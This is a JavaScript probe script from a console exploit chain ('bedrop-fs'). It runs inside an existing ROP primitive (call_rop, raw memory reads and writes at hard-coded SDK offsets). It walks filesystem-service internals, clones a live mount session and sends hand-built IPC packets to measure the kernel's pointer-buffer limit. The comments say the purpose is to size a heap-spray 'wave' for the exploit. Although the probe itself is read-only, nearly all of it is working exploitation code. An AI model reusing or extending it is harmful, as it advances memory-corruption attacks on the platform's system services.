// bedrop-fs pointer-buffer ceiling probe — READ-ONLY transport-boundary mapping.
//
// WHY: the 2026-12-13 canary (SLOT_SIZE=0x2000) died at the kernel layer on every
// attempt: frag0 and trigger returned svc #0x22 result 0xce01 ("pointer buffer
// size exceeded", SwitchBrew), 23x deterministic, while every small-descriptor
// role (guards 0x301x2, fillers 16+0x7F0, canary, 1-byte spares) transported fine.
// Single-descriptor 0x800 transported (old runs), 0x2000 did not -> the fsp-srv
// domain pointer buffer P satisfies 0x800 <= P < 0x2000. This probe pins P.
//
// WHAT: on a CLONE of the live mount session (the same session shape the wave's
// savedHandle uses), send GetEntryType (cmd 7) and fragment-shaped (cmd 1002)
// requests carrying ONE X descriptor of varying declared size, path content
// "/bedropsweep\0" + 0xA5 filler. fsp-srv parses a 12-char path (smaller than
// anything this exploit has ever sent it), so a delivered request answers like
// the guard's absent-path renames did (0x202-class error); the kernel's pointer
// buffer check is size-based and content-independent, so 0xce01 vs 0 maps P.
//
// READ-ONLY: no writes, no scratch tree, no waves, no PID changes. The probe
// never touches the SDK's own mount session (only handles this probe opened).
// Every send is a nonexistent-path query — the same traffic class the guard ran
// all day. A failed send is never delivered (0xce01 = kernel reject).
//
// OFFSETS (all independently derived for this port, see foundation-probe.js):
//   F_Tick          0x140db0  nn::os::GetSystemTick            (symbol table)
//   F_FindMount     0x0ae940  nn::fs::detail::Find             (symbol table)
//   SendSync        0x157df0  nn::sf::hipc::SendSyncRequest    (symbol table)
//   F_CloseHandle   0x175644  svc #0x16 wrapper                (svc scan)
//
// Packet shapes copied verbatim from civfs src/core/steps/setup.mjs (fw-proven):
//   cmd 7/1002 one X desc:  prepPacket(pkt, (4|(1<<16))>>>0, 8, [[16,SFCI],[24,cmd]])
//                           + writeXDesc(pkt, 8, buf, size)
//   two X desc (rename):    prepPacket(pkt, (4|(2<<16))>>>0, 8, [[32,SFCI],[40,cmd]])
//                           + writeXDesc(pkt, 8, buf0, s0) + writeXDesc(pkt, 16, buf1, s1, 1)
(async () => {
    try {
        const O = {
            F_Tick:        0x140db0n,
            F_FindMount:   0x0ae940n,
            SendSync:      0x157df0n,
            F_CloseHandle: 0x175644n,
        };
        const SFCI = 0x49434653n; // "SFCI" request magic

        const hex = (v) => "0x" + BigInt(v).toString(16);
        const res = (v) => BigInt(v) & 0xffffffffn;

        function allocPage(bytes) {
            const raw = malloc(bytes + 0x2000);
            if (raw === 0n) return 0n;
            return (raw + 0xFFFn) / 0x1000n * 0x1000n;
        }

        // ----- civfs fw-verified transport / decode (ipc/transport.js, decode.js) -----
        function prepPacket(buf, tag0, tag1, words) {
            for (let i = 0n; i < 0x200n; i += 8n) write64(buf + i, 0n);
            write32(buf, BigInt(tag0) & 0xFFFFFFFFn);
            write32(buf + 4n, BigInt(tag1) & 0xFFFFFFFFn);
            for (const [off, v] of words) write32(buf + BigInt(off), BigInt(v) & 0xFFFFFFFFn);
        }
        function sendIPC(handle, buf) {
            return call_rop(sdk_base + O.SendSync, BigInt(handle), buf, 0x1000n);
        }
        function closeHandle(handle) {
            if (!handle) return;
            try { call_rop(sdk_base + O.F_CloseHandle, BigInt(handle)); } catch (e) {}
        }
        function cmifReply(buf) {
            const U32 = (o) => Number(read32(buf + BigInt(o))) >>> 0;
            const t0 = U32(0), t1 = U32(4);
            let at = 8;
            const copies = [], moves = [];
            if ((t1 >>> 31) !== 0) {
                const sp = U32(8); at = 12;
                if (sp & 1) at += 8;
                let n = (sp >>> 1) & 15;
                for (let i = 0; i < n; i++) copies.push(U32(at + 4 * i));
                at += n * 4;
                n = (sp >>> 5) & 15;
                for (let i = 0; i < n; i++) moves.push(U32(at + 4 * i));
                at += n * 4;
            }
            at += (t0 >>> 16 & 15) * 8;
            at += ((t0 >>> 20 & 15) + (t0 >>> 24 & 15) + (t0 >>> 28 & 15)) * 12;
            at = (at + 15) & ~15;
            return { at, result: U32(at + 8), data: at + 16, copies, moves };
        }
        // Exact copy of civfs ipc/transport.js writeXDesc (fw-verified encoding;
        // proven at 0x300/0x7F0 all day; encoding checked offline for 0x2000:
        // 0x2000<<16 = 0x20000000 fits u32/u16 size field, no wrap).
        function writeXDesc(buf, descOffset, dataAddr, dataSize, descriptorIndex) {
            descriptorIndex = descriptorIndex || 0;
            const addrLow  = Number(dataAddr & 0xFFFFFFFFn);
            const addr3235 = Number((dataAddr >> 32n) & 0xFn);
            const addr3638 = Number((dataAddr >> 36n) & 0x7n);
            const word0 = (dataSize << 16) | (addr3638 << 6) | (addr3235 << 12) |
                (descriptorIndex & 0x3F);
            write32(buf + BigInt(descOffset), BigInt(word0 >>> 0));
            write32(buf + BigInt(descOffset + 4), BigInt(addrLow >>> 0));
        }
        // Control cmd=1 CopyFromCurrentDomain -> a plain handle of our own.
        function cloneObject(sessionHandle, objId) {
            const buf = allocPage(0x2000);
            prepPacket(buf, 5, 9, [[16, SFCI], [24, 1], [32, objId]]);
            const transport = Number(sendIPC(sessionHandle, buf)) >>> 0;
            if (transport !== 0) return { transport, reply: null, handle: 0 };
            const reply = cmifReply(buf);
            return {
                transport, reply,
                handle: (reply.result === 0 && reply.moves.length) ? (reply.moves[0] >>> 0) : 0,
            };
        }
        function writeStr(buf, str) {
            for (let i = 0; i < str.length; i++) write8(buf + BigInt(i), BigInt(str.charCodeAt(i)) & 0xFFn);
            write8(buf + BigInt(str.length), 0n);
        }

        // One sweep packet, reused: content never changes, only the descriptor size.
        // Path "/bedropsweep" cannot exist on the console (nothing creates it), so
        // fsp-srv answers 0x202-class without touching anything.
        const SWEEP_PATH = "/bedropsweep";
        function makeSweepPkt(cmd, size) {
            const pkt = allocPage(0x2000);
            if (!pkt) return 0n;
            prepPacket(pkt, (4 | (1 << 16)) >>> 0, 8, [[16, SFCI], [24, cmd]]);
            writeXDesc(pkt, 8, sweepBuf, size);
            return pkt;
        }

        await log("[PB] === bedrop-fs pointer-buffer ceiling probe ===");
        await log("[PB] sdk_base=" + hex(sdk_base) + "  main_base=" + hex(main_base));

        // 1. call_rop sanity
        await log("[PB] 1. F_Tick = " + hex(call_rop(sdk_base + O.F_Tick)));

        // 2. mount discovery (foundation-probe steps 2-3, verbatim)
        const accOut = malloc(8);
        write64(accOut, 0n);
        const namePtr = alloc_string("user0");
        const fr = res(call_rop(sdk_base + O.F_FindMount, accOut, namePtr));
        const acc = read64(accOut);
        await log("[PB] 2. F_FindMount('user0') rc=" + hex(fr) + "  acc=" + hex(acc));
        if (fr !== 0n || acc === 0n) { await log("[PB] FATAL: user0 mount not found; stop"); return; }
        const impl = read64(acc + 0x28n);
        const service = read64(impl + 0x10n);
        const objId = Number(read32(service + 0x18n)) >>> 0;
        const manager = read64(service + 0x10n);
        const slots = read64(manager + 0x10n);
        if (!impl || !service || !manager || !slots) {
            await log("[PB] FATAL: accessor walk hit a null; stop"); return;
        }

        // 3. slot scan — the MC fix: the live session handle is NOT at slot 0.
        let liveHandle = 0, liveSlot = -1;
        for (let i = 0; i < 32; i++) {
            const cand = Number(read32(slots + BigInt(i * 4))) >>> 0;
            if (!cand || cand >= 0xFFFF8000) continue;
            const probe = cloneObject(cand, objId);
            if (probe.handle) {
                liveHandle = cand; liveSlot = i;
                closeHandle(probe.handle);
                await log("[PB] 3. slot scan: live session at slot " + i + "  handle=" + hex(cand));
                break;
            }
        }
        if (!liveHandle) { await log("[PB] FATAL: no live session in the slot table; stop"); return; }

        // 4. clone — the wave's savedHandle is a clone of this session too; the
        //    sweep runs on the clone so the SDK's own FS traffic is never touched.
        const cl = cloneObject(liveHandle, objId);
        await log("[PB] 4. CloneObject(mount) transport=" + hex(cl.transport) +
                 "  handle=" + hex(cl.handle));
        if (!cl.handle) { await log("[PB] FATAL: clone failed; stop"); return; }
        const H = cl.handle;

        // sweep buffers: same allocPage geometry as the wave's triggerBuf/fragmentBufs
        const sweepBuf = allocPage(0x2000);
        const sweepBuf2 = allocPage(0x2000);
        if (!sweepBuf || !sweepBuf2) {
            closeHandle(H);
            await log("[PB] FATAL: sweep buffer alloc failed; stop"); return;
        }
        writeStr(sweepBuf, SWEEP_PATH);
        for (let i = SWEEP_PATH.length + 1; i < 0x2000; i++) write8(sweepBuf + BigInt(i), 0xA5n);
        writeStr(sweepBuf2, SWEEP_PATH);
        for (let i = SWEEP_PATH.length + 1; i < 0x2000; i++) write8(sweepBuf2 + BigInt(i), 0xA5n);

        // One send + log. Returns {t, r}; t = svc result, r = reply result (or null).
        async function probeSend(tag, cmd, size, pktOverride) {
            const pkt = pktOverride !== undefined ? pktOverride : makeSweepPkt(cmd, size);
            if (!pkt) { await log("[PB] " + tag + " ALLOC-FAIL"); return { t: -1, r: null }; }
            const t = Number(sendIPC(H, pkt)) >>> 0;
            let r = null;
            if (t === 0) {
                try { r = Number(cmifReply(pkt).result) >>> 0; } catch (e) { r = null; }
            }
            await log("[PB] " + tag + " S=" + hex(size) + " t=" + hex(t) +
                      " r=" + (r === null ? "n/a" : hex(r)));
            return { t, r };
        }

        // 5. sanity: tiny descriptor must transport (proves probe machinery)
        await log("[PB] 5. sanity (expect t=0 r=0x202):");
        const sanity = await probeSend("sanity-cmd7", 7, 0x100);
        if (sanity.t !== 0) {
            closeHandle(H);
            await log("[PB] FATAL: sanity send failed; probe machinery broken, stop"); return;
        }

        // 6. cmd 7 coarse sweep 0x800..0x2000 step 0x100
        await log("[PB] 6. cmd7 coarse sweep:");
        const coarse = [];
        for (let S = 0x800; S <= 0x2000; S += 0x100) {
            const { t } = await probeSend("cmd7", 7, S);
            coarse.push({ S, ok: t === 0 });
        }
        const firstBad7 = coarse.find(c => !c.ok);
        const lastGood7 = firstBad7 ? coarse[coarse.indexOf(firstBad7) - 1] : null;
        let P7 = lastGood7 ? lastGood7.S : 0;
        await log("[PB]    coarse: P(cmd7) >= " + hex(P7) +
                  (firstBad7 ? ", first fail 0x" + firstBad7.S.toString(16) : ", no fail in range"));

        // 7. cmd 7 boundary refinement (0x10 steps between last good and first bad)
        let fine7 = [];
        if (firstBad7 && lastGood7) {
            await log("[PB] 7. cmd7 boundary refine:");
            for (let S = lastGood7.S + 0x10; S < firstBad7.S; S += 0x10) {
                const { t } = await probeSend("cmd7+", 7, S);
                fine7.push({ S, ok: t === 0 });
                if (t === 0) P7 = S;
            }
        }
        await log("[PB]    P(cmd7) = " + hex(P7));

        // 8. determinism: 3 repeats at P and P+0x10 (the wave failed 23x deterministically)
        await log("[PB] 8. determinism at P / P+0x10:");
        for (let k = 0; k < 3; k++) await probeSend("rep-P", 7, P7);
        for (let k = 0; k < 3; k++) await probeSend("rep-P+10", 7, P7 + 0x10);

        // 9. cmd 1002 (fragment shape) — same domain, but prove it empirically
        await log("[PB] 9. cmd1002 coarse sweep:");
        let P1002 = 0;
        for (let S = 0x800; S <= 0x2000; S += 0x100) {
            const { t } = await probeSend("cmd1002", 1002, S);
            if (t === 0) P1002 = S; else break;
        }
        if (P1002 > 0 && P1002 < 0x2000) {
            await log("[PB]    cmd1002 boundary refine:");
            for (let S = P1002 + 0x10; S < P1002 + 0x100 && S <= 0x2000; S += 0x10) {
                const { t } = await probeSend("cmd1002+", 1002, S);
                if (t === 0) P1002 = S; else break;
            }
        }
        await log("[PB]    P(cmd1002) = " + hex(P1002));

        // 10. per-descriptor vs per-total: two X descriptors in one request.
        //     control: 2 x (P/2)  (total P — must transport if two-desc requests are accepted)
        //     test:    2 x P     (total 2P — transports => per-descriptor cap,
        //                                        0xce01  => per-request-total cap)
        await log("[PB] 10. two-descriptor test (rename layout, cmd 7):");
        function makeTwoDescPkt(size) {
            const pkt = allocPage(0x2000);
            if (!pkt) return 0n;
            prepPacket(pkt, (4 | (2 << 16)) >>> 0, 8, [[32, SFCI], [40, 7]]);
            writeXDesc(pkt, 8, sweepBuf, size);
            writeXDesc(pkt, 16, sweepBuf2, size, 1);
            return pkt;
        }
        const half = Math.floor(P7 / 2);
        const ctrl = await probeSend("ctrl-2xP/2", 7, half, makeTwoDescPkt(half));
        const test = await probeSend("test-2xP", 7, P7, makeTwoDescPkt(P7));
        let shape = "UNDETERMINED";
        if (ctrl.t === 0 && test.t === 0) shape = "PER-DESCRIPTOR (cap " + hex(P7) + " each)";
        else if (ctrl.t === 0 && test.t !== 0) shape = "PER-TOTAL (cap " + hex(P7) + " per request)";
        else if (ctrl.t !== 0) shape = "TWO-DESC REJECTED AT ALL (ctrl t=" + hex(ctrl.t) + ")";
        await log("[PB]    verdict: " + shape);

        // 11. summary
        const P = Math.min(P7, P1002 || P7);
        await log("[PB] 11. SUMMARY: P(cmd7)=" + hex(P7) + "  P(cmd1002)=" + hex(P1002) +
                  "  shape=" + shape);
        await log("[PB]    usable SLOT_SIZE (single-desc) = " + hex(P) +
                  "   -> reach: run k needs (k-1)*0x1000-0x990+0x13 <= 5*S");
        // reach inline (mirror of tools/.tmp-reach-scan.mjs closed form)
        let maxRun = 0;
        for (let k = 2; k <= 12; k++) {
            const need = (k - 1) * 0x1000 - 0x990 + 0x13;
            if (need <= 5 * P) maxRun = k;
        }
        await log("[PB]    max reachable run at SLOT_SIZE=" + hex(P) + ": " + maxRun);

        closeHandle(H);
        await log("[PB] done (read-only; probe-opened handles closed)");
    } catch (e) {
        await log("[PB] EXCEPTION: " + (e && e.message ? e.message : String(e)));
    }
})();